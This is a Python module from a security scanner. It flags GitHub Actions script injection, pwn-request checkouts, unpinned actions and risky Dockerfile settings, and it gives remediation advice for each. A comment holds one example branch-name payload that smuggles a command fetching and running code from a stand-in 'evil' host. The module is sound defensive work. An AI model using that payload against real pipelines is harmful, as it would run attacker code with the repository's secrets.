"""CI/CD and container definitions: GitHub Actions workflows and Dockerfiles.

The pipeline is part of the attack surface. A workflow that pastes a pull request's
title into a shell step runs whatever a stranger typed, with the repository's token; a
`pull_request_target` workflow that checks out the PR's code hands a fork the secrets.
These are real, repeatedly exploited bug classes (GitHub Security Lab's "pwn requests",
the 2025 tj-actions tag hijack), and no source-code rule sees them.

Workflows are read line by line rather than through a YAML parser, because the project
has no required dependencies and PyYAML is optional. What matters is narrow enough for
that: which lines are shell (`run:`) or JavaScript (`script:`) bodies, which triggers the
file declares, and what each `uses:` points at. Findings are labelled pattern matches
accordingly. Dockerfiles are parsed per instruction, continuation lines joined.
"""

from __future__ import annotations

import re
import threading
from typing import Dict, Iterator, List, Optional, Tuple

from ..core.context import ScanContext
from ..core.engine import FileScanModule, register
from ..core.finding import Confidence, Finding, Severity
from ..core.redact import splice_mask
from ..core.walker import ScanFile

_WORKFLOW_PATH = re.compile(r"(^|/)\.github/workflows/[^/]+\.ya?ml$")

# Event fields an outside contributor controls. From GitHub Security Lab's list of
# untrusted input; a branch name is as dangerous as a title (`a";curl evil|sh;"`).
_UNTRUSTED = re.compile(
    r"github\.head_ref\b"
    r"|github\.event\.(?:"
    r"issue\.(?:title|body)"
    r"|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)"
    r"|(?:comment|review|review_comment)\.body"
    r"|discussion\.(?:title|body)"
    r"|pages(?:\[\d+\]|\.\*)?\.page_name"
    r"|(?:commits(?:\[\d+\]|\.\*)?|head_commit)\.(?:message|author\.(?:email|name))"
    r"|workflow_run\.(?:head_branch|head_commit\.(?:message|author\.(?:email|name)))"
    r")\b"
)
_EXPR = re.compile(r"\$\{\{(.*?)\}\}")
_CODE_KEY = re.compile(r"^(\s*)(?:-\s+)?(run|script)\s*:\s*(.*)$")
_USES = re.compile(r"^\s*(?:-\s+)?uses\s*:\s*[\"']?([^\s\"'#]+)")
_SHA = re.compile(r"^[0-9a-f]{40}$")
# Triggers where the workflow runs with secrets or a write token on outside input.
_PRIVILEGED_TRIGGERS = ("pull_request_target", "issue_comment", "issues", "discussion", "discussion_comment", "workflow_run")
_PR_HEAD_REF = re.compile(
    r"^\s*ref\s*:.*(?:github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/)"
)

_SECRET_NAME = re.compile(r"(?i)(?:passw(?:or)?d|secret|token|api[_-]?key|private[_-]?key|access[_-]?key|credential)")


def _rule(**kw) -> Dict[str, object]:
    return kw


RULES: Dict[str, Dict[str, object]] = {
    "cicd.gha.script-injection": _rule(
        title="Untrusted input injected into a workflow script",
        severity=Severity.HIGH,
        cwe="CWE-78",
        remediation=(
            "Never put ${{ github.event.* }} text straight into run: or script:. Pass it "
            "through env: (env: TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in "
            "the script, so it is data to the shell, not code."
        ),
        references=["https://securitylab.github.com/resources/github-actions-untrusted-input/"],
    ),
    "cicd.gha.pwn-request": _rule(
        title="pull_request_target workflow checks out the pull request's code",
        severity=Severity.CRITICAL,
        cwe="CWE-829",
        remediation=(
            "pull_request_target runs with secrets and a write token. Do not check out the PR "
            "head in it. Build untrusted code in a pull_request workflow, and hand results to "
            "a privileged workflow_run job as artifacts, treating them as untrusted."
        ),
        references=["https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"],
    ),
    "cicd.gha.unpinned-action": _rule(
        title="Third-party action pinned to a tag, not a commit",
        severity=Severity.LOW,
        cwe="CWE-829",
        remediation=(
            "A tag can be moved to malicious code, as happened to tj-actions/changed-files in "
            "2025. Pin to the full commit SHA (uses: owner/action@<sha> # v1.2.3); Dependabot "
            "keeps SHA pins up to date."
        ),
        references=["https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#using-third-party-actions"],
    ),
    "cicd.gha.branch-pinned-action": _rule(
        title="Third-party action pinned to a branch",
        severity=Severity.MEDIUM,
        cwe="CWE-829",
        remediation=(
            "A branch changes on every push to it, so each run may execute different code. "
            "Pin to the full commit SHA (uses: owner/action@<sha> # main as of <date>)."
        ),
        references=["https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#using-third-party-actions"],
    ),
    "cicd.gha.write-all": _rule(
        title="Workflow token granted every write permission",
        severity=Severity.MEDIUM,
        cwe="CWE-250",
        remediation="Replace write-all with the specific scopes the job needs, e.g. permissions: contents: read.",
    ),
    "cicd.gha.unsecure-commands": _rule(
        title="Deprecated unsafe workflow commands re-enabled",
        severity=Severity.HIGH,
        cwe="CWE-77",
        remediation="Remove ACTIONS_ALLOW_UNSECURE_COMMANDS; use $GITHUB_ENV and $GITHUB_PATH files instead of set-env/add-path.",
    ),
    "cicd.docker.runs-as-root": _rule(
        title="Container image runs as root",
        severity=Severity.MEDIUM,
        cwe="CWE-250",
        remediation=(
            "Add a non-root user to the final stage and switch to it (RUN useradd -r app, "
            "then USER app), so a compromise of the app is not root in the container."
        ),
    ),
    "cicd.docker.unpinned-base": _rule(
        title="Base image not pinned to a version",
        severity=Severity.LOW,
        cwe="CWE-1357",
        remediation="Pin a version tag, ideally with its digest (FROM python:3.12-slim@sha256:...), so builds are reproducible and reviewable.",
    ),
    "cicd.docker.secret-in-image": _rule(
        title="Secret baked into the image",
        severity=Severity.HIGH,
        cwe="CWE-798",
        remediation=(
            "ENV and ARG values are stored in the image's layers and history, readable by "
            "anyone who can pull it. Rotate the value, and supply it at run time or with "
            "a build secret (RUN --mount=type=secret)."
        ),
    ),
    "cicd.docker.add-remote-url": _rule(
        title="ADD downloads a URL without checksum verification",
        severity=Severity.LOW,
        cwe="CWE-494",
        remediation="Use ADD --checksum=sha256:<hash> <url>, or curl with a pinned checksum, so a changed download fails the build.",
    ),
}


def _is_dockerfile(sf: ScanFile) -> bool:
    return sf.language == "dockerfile"


@register
class CicdModule(FileScanModule):
    name = "cicd"
    description = "GitHub Actions workflows and Dockerfiles: injection, pwn requests, pinning, root, baked secrets"
    phase = "code"

    def __init__(self) -> None:
        self._stats: Dict[str, int] = {}
        # "owner/action@ref" -> [(path, line, source line)], filled from worker threads.
        self._uses: Dict[str, List[Tuple[str, int, str]]] = {}
        self._lock = threading.Lock()

    def prepare(self, ctx: ScanContext) -> None:
        self._stats = {"workflows": 0, "dockerfiles": 0}
        self._uses = {}

    def finish(self, ctx: ScanContext) -> List[Finding]:
        """One finding per mutable action reference, however many workflows use it.

        The fix is one change per action (pin it), so listing each `uses:` line as its
        own finding only buries the rest of the report: nvm alone uses one action in 14
        workflows. The first place is the location; the message counts the rest.
        """
        out: List[Finding] = []
        for target, places in sorted(self._uses.items()):
            places.sort()
            path, line, source = places[0]
            name, _, ref = target.rpartition("@")
            branch = ref in ("main", "master", "HEAD", "develop", "trunk", "dev")
            others = len(places) - 1
            elsewhere = f" It is used in {others} other place(s) too." if others else ""
            finding = self._finding(
                "cicd.gha.branch-pinned-action" if branch else "cicd.gha.unpinned-action",
                path,
                line,
                source,
                (
                    f"{name} runs whatever is on its {ref} branch at the time of each run."
                    if branch
                    else f"{name} is used at @{ref}, which its owner (or whoever compromises "
                    f"them) can repoint at different code without this repository changing."
                )
                + elsewhere,
            )
            finding.fingerprint_seed = target
            if others:
                finding.extra["occurrences"] = len(places)
            out.append(finding)
        return out

    def stats(self) -> Dict[str, int]:
        return dict(self._stats)

    def scan_file(self, sf: ScanFile, ctx: ScanContext) -> List[Finding]:
        if _WORKFLOW_PATH.search(sf.relpath):
            self._stats["workflows"] = self._stats.get("workflows", 0) + 1
            return list(self._workflow(sf.text, sf.relpath))
        if _is_dockerfile(sf):
            self._stats["dockerfiles"] = self._stats.get("dockerfiles", 0) + 1
            return list(self._dockerfile(sf.text, sf.relpath))
        return []

    # --- findings --------------------------------------------------------------------

    def _finding(
        self,
        rule_id: str,
        path: str,
        line: int,
        snippet: str,
        message: str,
        *,
        confidence: Confidence = Confidence.HIGH,
        severity: Optional[Severity] = None,
        detection: str = "regex",
    ) -> Finding:
        rule = RULES[rule_id]
        snippet = snippet.strip()
        return Finding(
            rule_id=rule_id,
            title=str(rule["title"]),
            severity=severity or rule["severity"],  # type: ignore[arg-type]
            confidence=confidence,
            message=message,
            path=path,
            line=line,
            snippet=snippet if len(snippet) <= 240 else snippet[:240] + "…",
            module=self.name,
            remediation=str(rule["remediation"]),
            references=list(rule.get("references", [])),  # type: ignore[arg-type]
            cwe=str(rule["cwe"]),
            tags=["cicd", "github-actions" if rule_id.startswith("cicd.gha") else "docker"],
            extra={"detection": detection},
        )

    # --- GitHub Actions --------------------------------------------------------------

    @staticmethod
    def _code_lines(lines: List[str]) -> Iterator[Tuple[int, str, str]]:
        """(line number, text, key) for every line that is a run:/script: body."""
        i = 0
        while i < len(lines):
            m = _CODE_KEY.match(lines[i])
            if not m:
                i += 1
                continue
            key_col = lines[i].index(m.group(2))
            rest = m.group(3).strip()
            if rest[:1] in ("|", ">"):
                j = i + 1
                while j < len(lines):
                    text = lines[j]
                    if text.strip() and (len(text) - len(text.lstrip())) <= key_col:
                        break
                    if text.strip():
                        yield j + 1, text, m.group(2)
                    j += 1
                i = j
            else:
                if rest:
                    yield i + 1, lines[i], m.group(2)
                i += 1

    def _workflow(self, text: str, path: str) -> Iterator[Finding]:
        lines = text.splitlines()
        triggers = self._triggers(lines)
        privileged = [t for t in _PRIVILEGED_TRIGGERS if t in triggers]

        for number, line, key in self._code_lines(lines):
            for expr in _EXPR.finditer(line):
                hit = _UNTRUSTED.search(expr.group(1))
                if not hit:
                    continue
                language = "shell" if key == "run" else "JavaScript"
                why = (
                    f" The workflow runs on {', '.join(privileged)}, with secrets and a write token."
                    if privileged
                    else ""
                )
                yield self._finding(
                    "cicd.gha.script-injection",
                    path,
                    number,
                    line,
                    f"{hit.group(0)} is pasted into a {key}: {language} body; anyone who can "
                    f"open an issue or pull request controls that text and can run commands.{why}",
                    severity=Severity.CRITICAL if privileged else Severity.HIGH,
                )
                break

        for i, line in enumerate(lines, 1):
            stripped = line.split("#", 1)[0]
            m = _USES.match(stripped)
            if m:
                target = m.group(1)
                if target.startswith(("./", "docker://")) or "@" not in target:
                    continue
                name, _, ref = target.rpartition("@")
                owner = name.split("/", 1)[0].lower()
                if owner in ("actions", "github") or _SHA.match(ref):
                    continue
                with self._lock:
                    self._uses.setdefault(target, []).append((path, i, line))
            if re.match(r"^\s*permissions\s*:\s*[\"']?write-all\b", stripped):
                yield self._finding(
                    "cicd.gha.write-all", path, i, line,
                    "permissions: write-all gives every step a token that can push code, edit "
                    "releases and change settings.",
                )
            if re.search(r"ACTIONS_ALLOW_UNSECURE_COMMANDS\s*:\s*[\"']?true", stripped, re.I):
                yield self._finding(
                    "cicd.gha.unsecure-commands", path, i, line,
                    "ACTIONS_ALLOW_UNSECURE_COMMANDS re-enables set-env and add-path, which let "
                    "anything printed to the log change later steps' environment.",
                )
            if "pull_request_target" in triggers and _PR_HEAD_REF.match(stripped):
                yield self._finding(
                    "cicd.gha.pwn-request", path, i, line,
                    "This workflow runs on pull_request_target, which has the repository's "
                    "secrets and a write token, and checks out the pull request's own code. "
                    "Any build or test step then runs a fork's code with those privileges.",
                )

    @staticmethod
    def _triggers(lines: List[str]) -> List[str]:
        """Event names under the top-level `on:` key, in its three YAML spellings."""
        found: List[str] = []
        for i, line in enumerate(lines):
            m = re.match(r"^[\"']?on[\"']?\s*:\s*(.*)$", line)
            if not m:
                continue
            rest = m.group(1).split("#", 1)[0].strip()
            if rest:  # on: push  |  on: [push, pull_request]
                found += re.findall(r"[A-Za-z_]+", rest)
                break
            for nxt in lines[i + 1 :]:
                if nxt.strip() and not nxt.startswith((" ", "\t", "-")):
                    break
                m2 = re.match(r"^\s{1,4}(?:-\s+)?([A-Za-z_]+)\s*:?", nxt)
                if m2 and (len(nxt) - len(nxt.lstrip())) <= 4:
                    found.append(m2.group(1))
            break
        return found

    # --- Dockerfile ------------------------------------------------------------------

    @staticmethod
    def _instructions(text: str) -> List[Tuple[int, str, str]]:
        """(first line number, INSTRUCTION, arguments) with continuation lines joined."""
        out: List[Tuple[int, str, str]] = []
        buf, start = "", 0
        for number, raw in enumerate(text.splitlines(), 1):
            line = raw.rstrip()
            if not buf and (not line.strip() or line.lstrip().startswith("#")):
                continue
            if not buf:
                start = number
            if line.endswith("\\"):
                buf += line[:-1] + " "
                continue
            buf += line
            parts = buf.strip().split(None, 1)
            if parts:
                out.append((start, parts[0].upper(), parts[1] if len(parts) > 1 else ""))
            buf = ""
        if buf.strip():
            parts = buf.strip().split(None, 1)
            out.append((start, parts[0].upper(), parts[1] if len(parts) > 1 else ""))
        return out

    def _dockerfile(self, text: str, path: str) -> Iterator[Finding]:
        lines = text.splitlines()
        instructions = self._instructions(text)
        stages: List[str] = []
        last_from: Optional[Tuple[int, str]] = None
        user: Optional[str] = None

        for number, op, args in instructions:
            source = lines[number - 1] if 0 < number <= len(lines) else args
            if op == "FROM":
                words = [w for w in args.split() if not w.startswith("--")]
                image = words[0] if words else ""
                alias = words[2] if len(words) >= 3 and words[1].lower() == "as" else None
                last_from, user = (number, image), None
                if image.lower() != "scratch" and image not in stages and "$" not in image and "@" not in image:
                    tag = image.rsplit("/", 1)[-1].partition(":")[2]
                    if not tag or tag == "latest":
                        yield self._finding(
                            "cicd.docker.unpinned-base", path, number, source,
                            f"{image} has {'the latest tag' if tag else 'no tag'}, so each build "
                            f"can pull a different image.",
                            detection="parsed",
                        )
                if alias:
                    stages.append(alias)
            elif op == "USER":
                user = args.split(":", 1)[0].strip()
            elif op in ("ENV", "ARG"):
                for name, value, offset in self._assignments(args, op):
                    if not value or value.startswith("$") or not _SECRET_NAME.search(name):
                        continue
                    line_text = lines[number - 1] if 0 < number <= len(lines) else ""
                    col = line_text.find(value)
                    shown = (
                        splice_mask(line_text, 0, (col, col + len(value)), value)
                        if col >= 0
                        else f"{op} {name}=<redacted>"
                    )
                    yield self._finding(
                        "cicd.docker.secret-in-image", path, number, shown,
                        f"{op} {name} is given a value in the Dockerfile; it is stored in the "
                        f"image and visible to anyone who can pull it.",
                        severity=Severity.HIGH if op == "ENV" else Severity.MEDIUM,
                        detection="parsed",
                    )
            elif op == "ADD" and re.search(r"(?:^|\s)https?://", args) and "--checksum" not in args:
                yield self._finding(
                    "cicd.docker.add-remote-url", path, number, source,
                    "ADD fetches this URL at build time and trusts whatever comes back.",
                    detection="parsed",
                )

        # A dev container is a developer's workstation image, not something deployed.
        devcontainer = path.startswith(".devcontainer/") or "/.devcontainer/" in path
        if last_from is not None and last_from[1].lower() != "scratch" and not devcontainer:
            if user is None or user in ("root", "0"):
                number, image = last_from
                yield self._finding(
                    "cicd.docker.runs-as-root", path, number, lines[number - 1] if number <= len(lines) else image,
                    "The final stage never switches to a non-root USER"
                    + (" (it sets USER root)" if user else "")
                    + f", so the container runs as root unless {image} itself sets a user.",
                    confidence=Confidence.MEDIUM,
                    detection="parsed",
                )

    @staticmethod
    def _assignments(args: str, op: str) -> List[Tuple[str, str, int]]:
        """NAME=value pairs of an ENV/ARG, including ENV's legacy `ENV NAME value` form."""
        pairs = re.findall(r"([A-Za-z_][A-Za-z0-9_]*)=(\"[^\"]*\"|'[^']*'|\S*)", args)
        if pairs:
            return [(n, v.strip("\"'"), 0) for n, v in pairs]
        if op == "ENV":
            parts = args.split(None, 1)
            if len(parts) == 2:
                return [(parts[0], parts[1].strip().strip("\"'"), 0)]
        return []
